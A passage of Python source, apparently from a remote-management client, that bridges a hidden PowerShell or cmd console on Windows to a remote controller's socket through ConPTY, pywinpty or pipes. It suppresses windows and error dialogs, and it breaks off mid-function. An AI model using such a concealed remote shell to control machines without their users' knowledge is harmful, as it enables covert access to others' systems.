# turns a request into a real CTRL_C_EVENT.  0x03 written to ConPTY only does
# that while the hosted program keeps ENABLE_PROCESSED_INPUT on; some
# long-running programs turn it off.  GenerateConsoleCtrlEvent always delivers
# the event, exactly like pressing Ctrl+C on a physical keyboard.  The helper
# ignores Ctrl+C for itself, so repeated presses cannot kill it.
_WINDOWS_CTRLC_HELPER = r'''
import ctypes
import sys
import time

k32 = ctypes.WinDLL('kernel32', use_last_error=True)
k32.AttachConsole.argtypes = [ctypes.c_uint32]
k32.AttachConsole.restype = ctypes.c_int
k32.FreeConsole.argtypes = []
k32.FreeConsole.restype = ctypes.c_int
k32.GenerateConsoleCtrlEvent.argtypes = [ctypes.c_uint32, ctypes.c_uint32]
k32.GenerateConsoleCtrlEvent.restype = ctypes.c_int
k32.SetConsoleCtrlHandler.argtypes = [ctypes.c_void_p, ctypes.c_int]
k32.SetConsoleCtrlHandler.restype = ctypes.c_int

pid = int(sys.argv[1])
k32.FreeConsole()
attached = False
for _ in range(100):
    if k32.AttachConsole(pid):
        attached = True
        break
    time.sleep(0.05)
if not attached:
    sys.exit(2)
k32.SetConsoleCtrlHandler(None, 1)
out = sys.stdout.buffer
out.write(b'R\n')
out.flush()
while True:
    line = sys.stdin.buffer.readline()
    if not line:
        break
    if line.strip() == b'C':
        # D = the console event was delivered, E = it was refused (the
        # caller then falls back to writing 0x03 itself).  Stay alive after
        # a failure so a later Ctrl+C can still be attempted.
        if k32.GenerateConsoleCtrlEvent(0, 0):
            out.write(b'D\n')
        else:
            out.write(b'E\n')
        out.flush()
sys.exit(0)
'''


class _WindowsCtrlCHelper(object):
    """A helper process attached to the shell's console (see above)."""

    def __init__(self, pid):
        self.proc = None
        self.ready = threading.Event()
        self.dead = threading.Event()
        self.lock = threading.Lock()
        self._cond = threading.Condition()
        self._response = None
        try:
            # CREATE_NO_WINDOW means the helper has no console of its own at
            # all; it calls FreeConsole() and then AttachConsole(shell), which
            # works for both a ConPTY and the hidden pipe-fallback console.
            # Without the flag a console window can flash when the client
            # itself is running without one.
            self.proc = subprocess.Popen(
                [sys.executable, '-c', _WINDOWS_CTRLC_HELPER, str(pid)],
                stdin=subprocess.PIPE, stdout=subprocess.PIPE,
                stderr=subprocess.DEVNULL, bufsize=0, close_fds=True,
                creationflags=(CREATE_NO_WINDOW if os.name == 'nt' else 0))
        except (OSError, ValueError):
            self.dead.set()
            self.ready.set()
            return
        threading.Thread(target=self._reader, name='windows-ctrlc-helper',
                         daemon=True).start()

    def _reader(self):
        """First line R = attached; later D/E = event delivered/refused."""
        first = True
        try:
            while True:
                line = self.proc.stdout.readline()
                if not line:
                    break
                tag = line.strip()
                if first:
                    first = False
                    if tag == b'R':
                        self.ready.set()
                        continue
                    break
                if tag in (b'D', b'E'):
                    with self._cond:
                        self._response = tag
                        self._cond.notify_all()
        except (OSError, ValueError):
            pass
        finally:
            with self._cond:
                self.dead.set()
                self.ready.set()
                self._cond.notify_all()

    def send(self):
        """Press Ctrl+C and wait for the helper's confirmation.

        False means the event was not delivered (helper missing, attach
        refused, GenerateConsoleCtrlEvent failed), so the caller writes 0x03
        as a fallback instead of assuming success."""
        if self.dead.is_set() or not self.ready.is_set() or self.proc is None:
            return False
        with self._cond:
            self._response = None
        with self.lock:
            try:
                self.proc.stdin.write(b'C\n')
                self.proc.stdin.flush()
            except (OSError, ValueError):
                self.dead.set()
                return False
        deadline = time.time() + 1.0
        with self._cond:
            while self._response is None and not self.dead.is_set():
                remaining = deadline - time.time()
                if remaining <= 0:
                    break
                self._cond.wait(remaining)
            return self._response == b'D'

    def close(self):
        self.dead.set()
        with self._cond:
            self._cond.notify_all()
        if self.proc is None:
            return
        try:
            self.proc.stdin.close()
        except (OSError, ValueError):
            pass
        try:
            self.proc.terminate()
        except OSError:
            pass
        try:
            self.proc.wait(timeout=0.5)
        except Exception:
            try:
                self.proc.kill()
            except OSError:
                pass


class _WindowsInputWriter(object):
    """Bounded, priority-aware writer for a Windows console input stream.

    WriteFile to a ConPTY input pipe is synchronous.  A program that stops
    reading (or a huge paste that fills the console input buffer) could park
    the old socket-reader thread forever, which also stopped Ctrl+C from being
    seen.  All input now goes through this daemon thread.  Ctrl+C cancels
    queued input and jumps ahead of a paste, and CancelSynchronousIo frees a
    blocked WriteFile so the interrupt is delivered immediately instead of
    after the paste drains.
    """

    def __init__(self, write_chunk, ctrl_c, max_pending=4 * 1024 * 1024):
        self._write_chunk = write_chunk
        self._ctrl_c = ctrl_c
        self._max_pending = max_pending
        self._cond = threading.Condition()
        self._data = bytearray()
        self._ctrl = 0
        self._stop = False
        self.dropped = 0
        self.failed = threading.Event()
        self.thread = threading.Thread(target=self._run,
                                       name='windows-shell-input', daemon=True)
        self.thread.start()

    def send(self, data):
        if not data or self.failed.is_set():
            return
        last_ctrl = data.rfind(b'\x03')
        with self._cond:
            if last_ctrl >= 0:
                # Ctrl+C cancels the line.  Drop bytes still queued before
                # it, otherwise they arrive after the shell's fresh prompt.
                self._data.clear()
                self._ctrl = min(self._ctrl + data.count(b'\x03'), 64)
                data = data[last_ctrl + 1:]
            room = max(0, self._max_pending - len(self._data))
            take = min(len(data), room)
            if take:
                self._data += data[:take]
            if take < len(data):
                self.dropped += len(data) - take
            has_ctrl = self._ctrl > 0
            self._cond.notify()
        # Free a WriteFile parked in a full console buffer even when the
        # Ctrl+C is the only pending byte (a paste that filled the buffer and
        # then pressed Ctrl+C).  Otherwise the interrupt waits for the write.
        if has_ctrl:
            self._cancel_blocked_write()

    def _cancel_blocked_write(self):
        """Best effort: stop a WriteFile stuck in a full console buffer."""
        try:
            import ctypes
            import ctypes.wintypes as wt
            tid = getattr(self.thread, 'native_id', None)
            if not tid:
                return
            k32 = ctypes.WinDLL('kernel32', use_last_error=True)
            k32.OpenThread.argtypes = [wt.DWORD, wt.BOOL, wt.DWORD]
            k32.OpenThread.restype = wt.HANDLE
            k32.CancelSynchronousIo.argtypes = [wt.HANDLE]
            k32.CancelSynchronousIo.restype = wt.BOOL
            k32.CloseHandle.argtypes = [wt.HANDLE]
            handle = k32.OpenThread(0x0001, False, tid)   # THREAD_TERMINATE
            if handle:
                try:
                    k32.CancelSynchronousIo(handle)
                finally:
                    k32.CloseHandle(handle)
        except Exception:
            pass

    def _run(self):
        while True:
            with self._cond:
                while not self._stop and not self._ctrl and not self._data:
                    self._cond.wait(0.2)
                if self._stop and not self._ctrl:
                    return
                if self._ctrl:
                    self._ctrl -= 1
                    chunk = None
                else:
                    chunk = bytes(self._data[:65536])
                    del self._data[:65536]
            try:
                if chunk is None:
                    ok = self._ctrl_c()
                else:
                    # None = the write was cancelled to deliver Ctrl+C;
                    # that is not a failure, so just let the event go next.
                    ok = self._write_chunk(chunk) is not False
            except Exception:
                ok = False
            if not ok:
                self.failed.set()
                return

    def close(self, wait=0.5):
        with self._cond:
            self._stop = True
            self._cond.notify()
        try:
            self.thread.join(wait)
        except Exception:
            pass


class _ConsoleOutputClassifier(object):
    """Separate a real console prompt from ConPTY's startup control bytes.

    ConPTY emits clear-screen, cursor and title sequences before the shell
    renders a prompt.  Treating those bytes as readiness disabled the startup
    watchdog and could leave the controller on a blank screen when the child
    never attached.  This small VT parser ignores CSI/OSC/DCS sequences and
    reports the first printable character.
    """

    __slots__ = ('_state', 'usable')

    def __init__(self):
        self._state = 0              # 0 text, 1 ESC, 2 CSI, 3 OSC/string,
                                     # 4 OSC ESC, 5 ESC intermediate
        self.usable = False

    def feed(self, data):
        if self.usable:
            return
        state = self._state
        for value in data:
            if state == 0:
                if value == 0x1b:
                    state = 1
                elif value >= 0x20 and value != 0x7f:
                    self.usable = True
                    break
            elif state == 1:
                if value == 0x5b:                 # '['
                    state = 2
                elif value in (0x5d, 0x50, 0x5e, 0x5f):  # ] P ^ _
                    state = 3
                elif 0x20 <= value <= 0x2f:       # ESC intermediate
                    state = 5
                else:
                    state = 0
            elif state == 2:
                if 0x40 <= value <= 0x7e:         # CSI final byte
                    state = 0
            elif state == 3:
                if value == 0x07:                 # BEL ends OSC
                    state = 0
                elif value == 0x1b:
                    state = 4
            elif state == 4:
                if value == 0x5c:                 # ESC \ (ST)
                    state = 0
                elif value != 0x1b:
                    state = 3
            else:
                if value < 0x20 or value > 0x2f:  # ESC intermediates, then final
                    state = 0
        self._state = state


def _shell_windows_conpty(sock, rows, cols):
    """Run PowerShell/cmd in a real Windows pseudo-console (ConPTY).

    This is the Windows equivalent of a Unix PTY.  Unlike the pipe fallback,
    the console host echoes typed characters, streams output as it is
    produced, and turns Ctrl+C into a real console event.  The pseudo-console
    input/output channels are synchronous, so reading always happens on its
    own thread and writing goes through _WindowsInputWriter.

    Raises RuntimeError with the failing API stage instead of returning False
    silently: a hidden Windows client made every setup error invisible, which
    is why a broken ConPTY quietly degraded to the non-echoing pipe fallback.
    """
    import ctypes
    import ctypes.wintypes as wt

    k32 = ctypes.WinDLL('kernel32', use_last_error=True)
    if not (hasattr(k32, 'CreatePseudoConsole')
            and hasattr(k32, 'ClosePseudoConsole')
            and hasattr(k32, 'ResizePseudoConsole')):
        raise RuntimeError('ConPTY needs Windows 10 1809 or newer')

    HANDLE = wt.HANDLE
    DWORD = wt.DWORD
    BOOL = wt.BOOL
    LPVOID = ctypes.c_void_p
    SIZE_T = ctypes.c_size_t
    HRESULT = ctypes.c_long
    COORD = type('COORD', (ctypes.Structure,), {
        '_fields_': [('X', ctypes.c_short), ('Y', ctypes.c_short)]})
    STARTUPINFO = type('STARTUPINFO', (ctypes.Structure,), {
        '_fields_': [
            ('cb', DWORD), ('lpReserved', wt.LPWSTR), ('lpDesktop', wt.LPWSTR),
            ('lpTitle', wt.LPWSTR), ('dwX', DWORD), ('dwY', DWORD),
            ('dwXSize', DWORD), ('dwYSize', DWORD),
            ('dwXCountChars', DWORD), ('dwYCountChars', DWORD),
            ('dwFillAttribute', DWORD), ('dwFlags', DWORD),
            ('wShowWindow', wt.WORD), ('cbReserved2', wt.WORD),
            ('lpReserved2', ctypes.POINTER(ctypes.c_byte)),
            ('hStdInput', HANDLE), ('hStdOutput', HANDLE),
            ('hStdError', HANDLE)]})
    STARTUPINFOEX = type('STARTUPINFOEX', (ctypes.Structure,), {
        '_fields_': [('StartupInfo', STARTUPINFO),
                     ('lpAttributeList', LPVOID)]})
    PROCESS_INFORMATION = type('PROCESS_INFORMATION', (ctypes.Structure,), {
        '_fields_': [('hProcess', HANDLE), ('hThread', HANDLE),
                     ('dwProcessId', DWORD), ('dwThreadId', DWORD)]})

    k32.CreatePipe.argtypes = [ctypes.POINTER(HANDLE), ctypes.POINTER(HANDLE),
                               LPVOID, DWORD]
    k32.CreatePipe.restype = BOOL
    k32.CreatePseudoConsole.argtypes = [COORD, HANDLE, HANDLE, DWORD,
                                        ctypes.POINTER(HANDLE)]
    k32.CreatePseudoConsole.restype = HRESULT
    k32.ResizePseudoConsole.argtypes = [HANDLE, COORD]
    k32.ResizePseudoConsole.restype = HRESULT
    k32.ClosePseudoConsole.argtypes = [HANDLE]
    k32.ClosePseudoConsole.restype = None
    k32.InitializeProcThreadAttributeList.argtypes = [
        LPVOID, DWORD, DWORD, ctypes.POINTER(SIZE_T)]
    k32.InitializeProcThreadAttributeList.restype = BOOL
    k32.UpdateProcThreadAttribute.argtypes = [
        LPVOID, DWORD, ctypes.c_size_t, LPVOID, SIZE_T, LPVOID, LPVOID]
    k32.UpdateProcThreadAttribute.restype = BOOL
    k32.DeleteProcThreadAttributeList.argtypes = [LPVOID]
    k32.DeleteProcThreadAttributeList.restype = None
    k32.CreateProcessW.argtypes = [
        wt.LPCWSTR, wt.LPWSTR, LPVOID, LPVOID, BOOL, DWORD, LPVOID,
        wt.LPCWSTR, ctypes.POINTER(STARTUPINFO),
        ctypes.POINTER(PROCESS_INFORMATION)]
    k32.CreateProcessW.restype = BOOL
    k32.SetErrorMode.argtypes = [DWORD]
    k32.SetErrorMode.restype = DWORD
    k32.ReadFile.argtypes = [HANDLE, LPVOID, DWORD,
                             ctypes.POINTER(DWORD), LPVOID]
    k32.ReadFile.restype = BOOL
    k32.WriteFile.argtypes = [HANDLE, LPVOID, DWORD,
                              ctypes.POINTER(DWORD), LPVOID]
    k32.WriteFile.restype = BOOL
    k32.TerminateProcess.argtypes = [HANDLE, ctypes.c_uint]
    k32.TerminateProcess.restype = BOOL
    k32.GetExitCodeProcess.argtypes = [HANDLE, ctypes.POINTER(DWORD)]
    k32.GetExitCodeProcess.restype = BOOL
    k32.WaitForSingleObject.argtypes = [HANDLE, DWORD]
    k32.WaitForSingleObject.restype = DWORD
    k32.CloseHandle.argtypes = [HANDLE]
    k32.CloseHandle.restype = BOOL

    PROC_THREAD_ATTRIBUTE_PSEUDOCONSOLE = 0x00020016
    EXTENDED_STARTUPINFO_PRESENT = 0x00080000
    CREATE_UNICODE_ENVIRONMENT = 0x00000400
    ERROR_OPERATION_ABORTED = 995
    ERROR_INSUFFICIENT_BUFFER = 122
    SEM_FAILCRITICALERRORS = 0x0001
    SEM_NOGPFAULTERRORBOX = 0x0002
    SEM_NOOPENFILEERRORBOX = 0x8000

    def close(handle):
        if handle:
            try:
                k32.CloseHandle(handle)
            except Exception:
                pass

    in_read = in_write = out_read = out_write = None
    hpc = None
    attr_buf = None
    attr_ready = False
    si = STARTUPINFOEX()
    pi = PROCESS_INFORMATION()
    stage = 'starting'
    try:
        stage = 'CreatePipe(input)'
        in_read, in_write = HANDLE(), HANDLE()
        out_read, out_write = HANDLE(), HANDLE()
        if not k32.CreatePipe(ctypes.byref(in_read), ctypes.byref(in_write),
                              None, 0):
            raise OSError(ctypes.get_last_error(), 'CreatePipe(input)')
        stage = 'CreatePipe(output)'
        if not k32.CreatePipe(ctypes.byref(out_read), ctypes.byref(out_write),
                              None, 0):
            raise OSError(ctypes.get_last_error(), 'CreatePipe(output)')
        stage = 'CreatePseudoConsole'
        hpc = HANDLE()
        hr = k32.CreatePseudoConsole(
            COORD(max(1, int(cols)), max(1, int(rows))),
            in_read, out_write, 0, ctypes.byref(hpc))
        if hr != 0:
            raise OSError(hr, 'CreatePseudoConsole')

        stage = 'InitializeProcThreadAttributeList'
        # The attribute list is allocated separately because ctypes cannot
        # pass a pointer-to-pointer the way InitializeProcThreadAttributeList
        # wants.  The first call reports the required size in ERROR_INSUFFICIENT_
        # BUFFER; that is expected, not a failure.
        need = SIZE_T()
        k32.InitializeProcThreadAttributeList(
            None, 1, 0, ctypes.byref(need))
        if need.value <= 0:
            raise OSError(ctypes.get_last_error(),
                          'InitializeProcThreadAttributeList(size)')
        attr_buf = ctypes.create_string_buffer(max(1, need.value))
        if not k32.InitializeProcThreadAttributeList(
                ctypes.cast(attr_buf, LPVOID), 1, 0, ctypes.byref(need)):
            raise OSError(ctypes.get_last_error(),
                          'InitializeProcThreadAttributeList')
        attr_ready = True
        stage = 'UpdateProcThreadAttribute'
        if not k32.UpdateProcThreadAttribute(
                ctypes.cast(attr_buf, LPVOID), 0,
                PROC_THREAD_ATTRIBUTE_PSEUDOCONSOLE,
                ctypes.cast(hpc, LPVOID), ctypes.sizeof(HANDLE),
                None, None):
            raise OSError(ctypes.get_last_error(),
                          'UpdateProcThreadAttribute')

        si.StartupInfo.cb = ctypes.sizeof(STARTUPINFOEX)
        # Keep the Windows shell invisible even if the child ever creates its
        # own console instead of attaching to the pseudoconsole.
        si.StartupInfo.dwFlags = 0x00000001   # STARTF_USESHOWWINDOW
        si.StartupInfo.wShowWindow = 0        # SW_HIDE
        si.lpAttributeList = ctypes.cast(attr_buf, LPVOID)

        shell = 'powershell.exe' if shutil.which('powershell.exe') else 'cmd.exe'
        app = shutil.which(shell) or shell
        # -NoLogo starts printing the prompt immediately.  Profiles are left
        # enabled so aliases/functions the user relies on still exist.
        args = ' -NoLogo' if shell.lower() == 'powershell.exe' else ''
        cmdline = ctypes.create_unicode_buffer('"{}"{}'.format(app, args))
        # Sorted environment: some Windows components expect that layout, and
        # Python children still inherit PYTHONUNBUFFERED=1 / UTF-8.
        env = _shell_child_env()
        items = sorted(((k, v) for k, v in env.items()
                        if k and '=' not in k), key=lambda item: item[0].upper())
        env_block = ctypes.create_unicode_buffer(
            '\0'.join('{}={}'.format(k, v) for k, v in items) + '\0\0')
        stage = 'CreateProcessW'
        # A child that cannot attach to its pseudoconsole must never raise a
        # modal hard-error dialog; the child inherits this error mode.
        old_error_mode = k32.SetErrorMode(
            SEM_FAILCRITICALERRORS | SEM_NOGPFAULTERRORBOX |
            SEM_NOOPENFILEERRORBOX)
        try:
            created = k32.CreateProcessW(
                app, cmdline, None, None, False,
                EXTENDED_STARTUPINFO_PRESENT | CREATE_UNICODE_ENVIRONMENT,
                ctypes.cast(env_block, LPVOID), None,
                ctypes.byref(si.StartupInfo), ctypes.byref(pi))
            create_error = 0 if created else ctypes.get_last_error()
        finally:
            k32.SetErrorMode(old_error_mode)
        if not created:
            raise OSError(create_error, 'CreateProcessW')
        # The pseudo-console owns the child ends after process creation; only
        # the parent ends may stay open (closing them is required to see EOF).
        close(in_read)
        close(out_write)
        in_read = out_write = None
        _shell_notice(sock, 'ConPTY child started (pid {}).'.format(
            pi.dwProcessId))
    except Exception as exc:
        # If CreateProcess succeeded but a later setup/notice step failed,
        # do not leave an orphan shell behind the closed pseudoconsole.
        try:
            if pi.hProcess:
                k32.TerminateProcess(pi.hProcess, 1)
        except Exception:
            pass
        close(in_write)
        close(out_read)
        close(in_read)
        close(out_write)
        if hpc:
            try:
                k32.ClosePseudoConsole(hpc)
            except Exception:
                pass
        close(pi.hThread)
        close(pi.hProcess)
        if attr_ready and attr_buf is not None:
            try:
                k32.DeleteProcThreadAttributeList(
                    ctypes.cast(attr_buf, LPVOID))
            except Exception:
                pass
        raise RuntimeError('{}: {}'.format(stage, exc))

    # The console is live.  Keep output draining on its own thread: ConPTY is
    # a synchronous pipe, and a full output buffer while we wait for input
    # would deadlock both the shell and this client.
    stop = threading.Event()
    output_usable = [False]
    classifier = _ConsoleOutputClassifier()

    def reader():
        # Keep draining even after the session is being torn down:
        # ClosePseudoConsole can block while output is still buffered in the
        # pipe, so stopping this thread first would deadlock the shutdown.
        buf = ctypes.create_string_buffer(65536)
        try:
            while True:
                n = DWORD()
                if not k32.ReadFile(out_read, buf, len(buf),
                                    ctypes.byref(n), None):
                    break
                if not n.value:
                    break
                chunk = buf.raw[:n.value]
                classifier.feed(chunk)
                if classifier.usable:
                    output_usable[0] = True
                if not _send_shell_output(sock, chunk):
                    break
        finally:
            stop.set()

    def write_chunk(data):
        view = memoryview(data)
        while view:
            written = DWORD()
            if not k32.WriteFile(in_write, bytes(view), len(view),
                                 ctypes.byref(written), None):
                if ctypes.get_last_error() == ERROR_OPERATION_ABORTED:
                    return None       # freed for a priority Ctrl+C
                return False
            if written.value <= 0:
                return False
            view = view[written.value:]
        return True

    helper = None
    writer = None
    startup_failed = False
    controller_closed = False
    exit_code = DWORD(0)
    reader_thread = threading.Thread(target=reader, name='conpty-reader',
                                     daemon=True)
    reader_thread.start()
    try:
        helper = _WindowsCtrlCHelper(pi.dwProcessId)

        def ctrl_c():
            # Prefer the real console event.  If the helper could not attach
            # (policy/VirtualDesktop restrictions), 0x03 still works whenever
            # the hosted program left ENABLE_PROCESSED_INPUT enabled.
            if helper is not None and helper.send():
                return True
            return write_chunk(b'\x03') is not False

        writer = _WindowsInputWriter(write_chunk, ctrl_c)
        watchdog_deadline = time.time() + 6.0
        while not stop.is_set() and not writer.failed.is_set():
            # A ConPTY child may stay alive without ever attaching to its
            # console; escape-only startup output is not a usable prompt.
            # Give up after a bounded wait and let the caller use pywinpty
            # or the pipe fallback.
            if not output_usable[0] and time.time() >= watchdog_deadline:
                startup_failed = True
                break
            # ConPTY keeps the output pipe open after the shell exits until
            # ClosePseudoConsole is called, so the process handle is the
            # reliable 'exit' signal; give the reader a moment to drain the
            # final prompt before tearing the session down.
            try:
                if k32.WaitForSingleObject(pi.hProcess, 0) == 0:
                    time.sleep(0.08)
                    stop.set()
                    try:
                        if not k32.GetExitCodeProcess(
                                pi.hProcess, ctypes.byref(exit_code)):
                            exit_code.value = 0
                    except Exception:
                        pass
                    if not output_usable[0]:
                        startup_failed = True
                    break
            except Exception:
                pass
            try:
                if _socket_pending(sock) > 0:
                    readable = [sock]
                else:
                    readable, _, _ = select.select([sock], [], [], 0.2)
            except (OSError, ValueError):
                controller_closed = True
                break
            if not readable:
                continue
            try:
                data = sock.recv(65536)
            except (OSError, ConnectionError, EOFError):
                controller_closed = True
                break
            if not data:
                controller_closed = True
                break
            writer.send(data)
        # stop can be set by the reader when the output pipe closes, so the
        # loop may end without the watchdog firing.  Any pre-prompt exit
        # means this console never became usable.
        if not controller_closed and not output_usable[0]:
            startup_failed = True
    except Exception as exc:
        # A silent death here left the controller's shell connected but empty
        # ("shows nothing"); report it through the shell channel instead.
        if not output_usable[0]:
            startup_failed = True
        try:
            _shell_notice(sock, 'ConPTY bridge stopped unexpectedly: {}'.format(
                str(exc) or exc.__class__.__name__))
        except Exception:
            pass
    finally:
        stop.set()
        try:
            if writer is not None:
                writer.close()
        except Exception:
            pass
        try:
            if helper is not None:
                helper.close()
        except Exception:
            pass
        try:
            # If the reader closed first, the process may already be gone.
            # Capture its real status before TerminateProcess overwrites it.
            k32.GetExitCodeProcess(pi.hProcess, ctypes.byref(exit_code))
        except Exception:
            pass
        try:
            k32.TerminateProcess(pi.hProcess, 1)
        except Exception:
            pass
        try:
            k32.WaitForSingleObject(pi.hProcess, 1000)
        except Exception:
            pass
        # Close the console before the pipe handles so ConPTY can flush its
        # final frame without blocking on a full output buffer.
        try:
            k32.ClosePseudoConsole(hpc)
        except Exception:
            pass
        try:
            reader_thread.join(1.0)
        except Exception:
            pass
        for handle in (in_write, out_read, pi.hThread, pi.hProcess):
            close(handle)
        if attr_ready and attr_buf is not None:
            try:
                k32.DeleteProcThreadAttributeList(ctypes.cast(attr_buf, LPVOID))
            except Exception:
                pass
    # A child that dies with STATUS_DLL_INIT_FAILED never attached to its
    # pseudoconsole, even if it managed to print an error first.  Do not
    # start a fallback shell for a controller that has already disconnected.
    if not controller_closed and exit_code.value == 0xC0000142:
        startup_failed = True
    return not startup_failed


def _shell_windows(sock, rows, cols):
    """Bridge a PowerShell/cmd console to the controller's socket."""
    # Diagnostics switch: exercise the last-resort pipe fallback even when
    # this machine has a working ConPTY.
    if os.name == 'nt' and os.environ.get('CMON_SHELL_PIPE') == '1':
        _shell_notice(sock, 'pipe fallback forced by CMON_SHELL_PIPE.')
        _shell_windows_pipes(sock)
        return
    # Prefer the built-in ConPTY bridge: it is a real terminal, so cmd.exe
    # echoes typed characters and live output is not hidden in a pipe buffer.
    if os.name == 'nt':
        _shell_notice(sock, 'Windows shell bridge starting.')
        try:
            if _shell_windows_conpty(sock, rows, cols):
                return
            print('[!] ConPTY shell did not become ready; using pywinpty/pipe '
                  'fallback.')
            _shell_notice(sock, 'ConPTY shell did not become ready; using '
                                'the fallback shell.')
        except Exception as exc:
            reason = str(exc) or exc.__class__.__name__
            print('[!] ConPTY shell failed ({}); trying pywinpty.'.format(reason))
            _shell_notice(sock, 'ConPTY unavailable: {}'.format(reason))
    try:
        import winpty                   # pywinpty >= 3.0.5: pip install pywinpty
    except Exception as exc:            # ImportError, or a missing DLL/OSError
        reason = str(exc) or exc.__class__.__name__
        print('[!] pywinpty is unavailable ({}); using the pipe fallback.'
              .format(reason))
        _shell_notice(sock, 'No ConPTY/pywinpty ({}); using the limited pipe '
                            'fallback (line input, local echo).'.format(reason))
        _shell_windows_pipes(sock)
        return

    shell = 'powershell.exe' if shutil.which('powershell.exe') else 'cmd.exe'
    # Same hidden-client rule as the pipe fallback: a shell that cannot
    # initialize must not raise a modal hard-error dialog.
    old_error_mode = None
    k32 = None
    try:
        import ctypes
        k32 = ctypes.windll.kernel32
        old_error_mode = k32.SetErrorMode(0x0001 | 0x0002 | 0x8000)
    except Exception:
        k32 = None
    try:
        try:
            pty = winpty.PtyProcess.spawn(shell, dimensions=(rows, cols),
                                          env=_shell_child_env())
        except TypeError:
            # Older pywinpty releases do not accept env=; the caller's
            # environment is inherited in that case.
            pty = winpty.PtyProcess.spawn(shell, dimensions=(rows, cols))
    except Exception as exc:
        reason = str(exc) or exc.__class__.__name__
        print('[!] pywinpty could not start the shell ({}); using the pipe '
              'fallback.'.format(reason))
        _shell_notice(sock, 'pywinpty failed ({}); using the limited pipe '
                            'fallback (line input, local echo).'.format(reason))
        _shell_windows_pipes(sock)
        return
    finally:
        if old_error_mode is not None:
            try:
                k32.SetErrorMode(old_error_mode)
            except Exception:
                pass

    stop = threading.Event()

    def reader():
        try:
            while not stop.is_set():
                try:
                    data = pty.read()       # str (Unicode) in pywinpty v3+
                except EOFError:
                    break
                if not data:
                    # A transient empty read must not kill output forever;
                    # only stop when the console process itself is gone.
                    alive = getattr(pty, 'isalive', None)
                    try:
                        if alive is not None and not alive():
                            break
                    except Exception:
                        break
                    time.sleep(0.01)
                    continue
                if isinstance(data, str):
                    data = data.encode('utf-8', 'replace')
                if not _send_shell_output(sock, data):
                    break
        except Exception:
            pass
        finally:
            stop.set()

    threading.Thread(target=reader, daemon=True).start()

    def write_chunk(data):
        try:
            pty.write(data.decode('utf-8', 'replace'))
            return True
        except (OSError, ValueError, EOFError):
            return False

    def ctrl_c():
        # pywinpty owns a real hidden console, and 0x03 reaches it as a key.
        return write_chunk(b'\x03')

    writer = _WindowsInputWriter(write_chunk, ctrl_c)
    try:
        while not stop.is_set() and not writer.failed.is_set():
            try:
                if _socket_pending(sock) > 0:
                    readable = [sock]
                else:
                    readable, _, _ = select.select([sock], [], [], 0.2)
            except (OSError, ValueError):
                break
            if not readable:
                # Do not wait for output to notice the console exited.
                alive = getattr(pty, 'isalive', None)
                try:
                    if alive is not None and not alive():
                        break
                except Exception:
                    pass
                continue
            try:
                data = sock.recv(65536)
            except (OSError, ConnectionError, EOFError):
                break
            if not data:
                break
            # Do not rewrite CR to CRLF here: the controller already sends a
            # lone CR for Enter, and pywinpty turns that into the Enter key.
            writer.send(data)
    except (OSError, ConnectionError, EOFError):
        pass
    finally:
        stop.set()
        writer.close()
        try:
            pty.terminate()
        except Exception:
            pass


def _filter_shell_keys(text):
    """Remove terminal escape sequences from pasted/typed pipe-fallback input.

    Returns (printable_text, unfinished_escape).  Arrow keys and function
    keys cannot be represented in a plain pipe; forwarding their raw bytes
    to PowerShell/cmd only inserts garbage into the command line.
    """
    out = []
    index = 0
    length = len(text)
    while index < length:
        char = text[index]
        if char != '\x1b':
            out.append(char)
            index += 1
            continue
        next_index = index + 1
        if next_index >= length:
            return ''.join(out), text[index:]
        if text[next_index] in ('[', 'O'):
            next_index += 1
            while next_index < length and not ('@' <= text[next_index] <= '~'):
                next_index += 1
            if next_index >= length:
                return ''.join(out), text[index:]
            index = next_index + 1
            continue
        index += 2
    return ''.join(out), ''


def _kill_windows_process_tree(pid):
    """Best effort: do not leave child programs behind after a forced close."""
    if os.name != 'nt':
        return
    try:
        subprocess.run(
            ['taskkill', '/F', '/T', '/PID', str(pid)],
            stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL, timeout=2,
            creationflags=CREATE_NO_WINDOW)
    except Exception:
        pass


def _shell_windows_pipes(sock):
    """Line-oriented last-resort fallback when no Windows PTY exists.

    A redirected cmd/PowerShell does not echo typed characters, and programs
    that insist on a console may buffer or refuse interactive input.  This
    mode therefore renders the typed line locally, submits complete lines on
    Enter, streams child output immediately, and uses the console-events
    helper for Ctrl+C (0x03 written to a pipe is not an interrupt).  ConPTY
    and pywinpty remain the real shell implementations; this keeps the
    session usable on locked-down systems where both are unavailable.
    """
    shell = 'powershell.exe' if shutil.which('powershell.exe') else 'cmd.exe'
    args = ['-NoLogo'] if shell.lower().endswith('powershell.exe') else []
    # A real hidden console is required for Ctrl+C: 0x03 written to a pipe is
    # just a byte.  CREATE_NEW_CONSOLE gives the helper a console to attach to
    # for GenerateConsoleCtrlEvent, while STARTF_USESHOWWINDOW/SW_HIDE keeps
    # the window invisible on normal desktops and servers.
    startupinfo = None
    creationflags = CREATE_NO_WINDOW
    if os.name == 'nt':
        startupinfo = subprocess.STARTUPINFO()
        startupinfo.dwFlags |= getattr(subprocess, 'STARTF_USESHOWWINDOW', 1)
        startupinfo.wShowWindow = getattr(subprocess, 'SW_HIDE', 0)
        creationflags = 0x00000010          # CREATE_NEW_CONSOLE
    # A pipe-fallback child that cannot initialize must not raise a modal
    # hard-error dialog on a hidden Windows client.  The mode is inherited at
    # CreateProcess time, so it can be restored immediately afterwards.
    old_error_mode = None
    k32 = None
    if os.name == 'nt':
        try:
            import ctypes
            k32 = ctypes.windll.kernel32
            old_error_mode = k32.SetErrorMode(0x0001 | 0x0002 | 0x8000)
        except Exception:
            k32 = None
    try:
        proc = subprocess.Popen([shell] + args, stdin=subprocess.PIPE, stdout=subprocess.PIPE,
                                stderr=subprocess.STDOUT, bufsize=0,
                                close_fds=True,          # never inherit socket handles
                                startupinfo=startupinfo,
                                creationflags=creationflags,
                                env=_shell_child_env())
    except OSError as exc:
        # Without this notice the shell channel just sat there empty.
        _shell_notice(sock, 'could not start {}: {}'.format(shell, exc))
        return
    finally:
        if old_error_mode is not None:
            try:
                k32.SetErrorMode(old_error_mode)
            except Exception:
                pass

    _shell_notice(sock, 'pipe shell ready (line input, local echo).')

    send_lock = threading.Lock()

    def send_raw(data):
        # Pipe-fallback output can also burst (dir /s, a long build log).
        # Never let one temporary SO_SNDTIMEO tear the shell down.
        with send_lock:
            return _send_shell_output(sock, data)

    stop = threading.Event()

    def pump():
        try:
            while not stop.is_set():
                chunk = os.read(proc.stdout.fileno(), 65536)
                if not chunk:
                    break
                send_raw(chunk)
        except OSError:
